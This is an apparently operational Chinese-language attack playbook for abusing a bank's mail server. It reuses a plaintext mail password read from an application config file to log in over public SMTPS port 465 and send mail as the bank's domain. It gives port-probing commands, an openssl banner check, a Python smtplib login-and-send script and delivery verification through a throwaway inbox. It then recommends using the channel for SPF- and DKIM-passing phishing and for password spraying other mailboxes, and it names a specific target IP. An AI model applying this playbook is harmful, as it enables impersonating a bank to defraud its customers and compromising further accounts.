# 邮件域 MX 主机 465 submission 公网开放 + 应用配置泄露邮件账号复用 → 银行域名可信发信通道

> 适用面：目标是「自己的邮件域 + 自建 Postfix/MTA + 应用配置里明文存业务发信账号」这一类。核心不是某个 CVE，而是两个常见缺陷叠加：
> ① submission(465) 未做源 IP 限制就暴露在公网；② 应用把发信账号口令明文写进配置并被读到。
> 一旦叠加，泄露口令就等价于「以官方域名义发信」的能力。

## 0. 与同环境其他条目的边界
- KB 693（AutoGestion scripts）：内网 192.168.199.245 上 plink 明文 SSH 口令，附「未认证 SMTP 中继 25」的**静态推断**（当轮未发信验证）。
- 本条：**公网**邮件主机 465 + SMTPS 认证复用，已实发并外部收件箱核收，两者互不替代。

## 1. 前置
1. 已从泄露点取到 `<USER>@<DOMAIN>` 的口令（本例来自应用主机 `C:\inetpub\Simuladores\Server\appsettings.json` 的 `MailConfiguration` 段，明文字段 `user` / `password`）。单条泄露不止这一处，读配置文件时全段抄下来（host/port/from 也一并记，可推断 MTA 与端口策略）。
2. `<MAIL_IP>:465/tcp` 从公网可达。SMTP 是裸 TCP，不经 HTTP 代理。
3. 本机 openssl + python3；一个自控外部邮箱（api.mail.tm 一类）做送达取证。

## 2. 步骤

### 2.1 解析邮件域、判端口存活
```bash
dig +short MX <DOMAIN>            # 取 MX → <MAIL_HOST>/<MAIL_IP>
timeout 5 bash -c 'echo >/dev/tcp/<MAIL_IP>/465' && echo 465_OPEN
timeout 5 bash -c 'echo >/dev/tcp/<MAIL_IP>/587' && echo 587_OPEN
```
只开 25、不开 465/587 → 认证复用这条路通常走不通（25 多为入站或内网白名单 relay）。

### 2.2 抓 banner 与 AUTH 能力（隐式 TLS）
```bash
openssl s_client -connect <MAIL_IP>:465 -quiet -crlf
# 交互里输入：
EHLO probe.local
```
命中形态：
```
220 <mail_host> ESMTP Postfix
250-<mail_host>
250-AUTH LOGIN PLAIN
```
无 `250-AUTH` 行 → submission 未开认证，改判是不是 IP 白名单 open relay（直接 `MAIL FROM/RCPT TO` 试外部收件人）。

### 2.3 认证 + 投递（一次判死，脚本化）
```python
import smtplib, ssl
s = smtplib.SMTP_SSL('<MAIL_HOST>', 465, context=ssl.create_default_context(), timeout=20)
print(s.login('<USER>@<DOMAIN>', '<MAILPASS>'))   # 期待 (235, b'2.7.0 Authentication successful')
print(s.sendmail('<USER>@<DOMAIN>', ['<YOU>@<MAILBOX>'],
      'Subject: probe\r\nFrom: <USER>@<DOMAIN>\r\nTo: <YOU>@<MAILBOX>\r\n\r\nhi'))
print('SENT'); s.quit()
```
判据（两条都要）：
- `235 2.7.0 Authentication successful`
- `250 2.0.0 Ok: queued as <queue-id>`

### 2.4 坐实真实送达（必做，别停在 queued）
轮询自控邮箱：
```bash
curl -s -H "Authorization: Bearer $MAILTM_TOKEN" https://api.mail.tm/messages | jq '.hydra:member[]|{subject,from,createdAt}'
```
看到匹配主题的新邮件 = 成立。再从原文 `Received:` 确认最后一跳是目标 MTA 的 IP/主机名，`Authentication-Results` 里 `spf=pass` / `dkim=pass` 才算「以官方域可信发信」，否则只是能发不能骗。

## 3. 判据汇总
成立需同时满足：465 开 + banner 是目标邮件主机 + EHLO 有 AUTH LOGIN + 235 认证通过 + 250 queued + 外部收件箱实际收到。少任一条都不算。

## 4. 失败时的常见原因
- `535/534`：口令错；或服务器只许内网 IP 认证；或只支持 587+STARTTLS（改 `smtplib.SMTP(host,587)` + `starttls()`）。
- 连接超时：端口没放行、前置防火墙按源 IP 白名单。
- 认证过但 `550/554 relay denied`：只允许本域寻址，把 From/收件人都改成认证账号自己再试。
- `queued` 却收不到：进垃圾箱/域信誉，看头部 Authentication-Results 判质量。
- 共享账号：多为批量业务共用，别高频重试，避免限速或锁定。

## 5. 复用的后续动作
- 前端整体不可用（例如 www 返回 503）时，这条通道仍可用于业务通知/验证信投递。
- 以银行域名发带落地页的邮件 = 钓鱼可信度显著提升（SPF/DKIM 由真实 MTA 盖章）。
- 对同域其他邮箱做口令喷洒时先探次数，注意共享账号频控。

## 6. 证据要点（脱敏）
- 目标：`mail.<DOMAIN>`（200.71.228.214），banner `220 mail.<DOMAIN> ESMTP Postfix`，EHLO `250-AUTH LOGIN PLAIN`
- `SMTP_SSL(...).login('<USER>@<DOMAIN>', <REDACTED>)` → `235 2.7.0 Authentication successful`；sendmail → `250 2.0.0 Ok: queued as ...`
- 约 15s 后 `api.mail.tm/messages` 返回 200，收件列表出现该主题 → 投递链坐实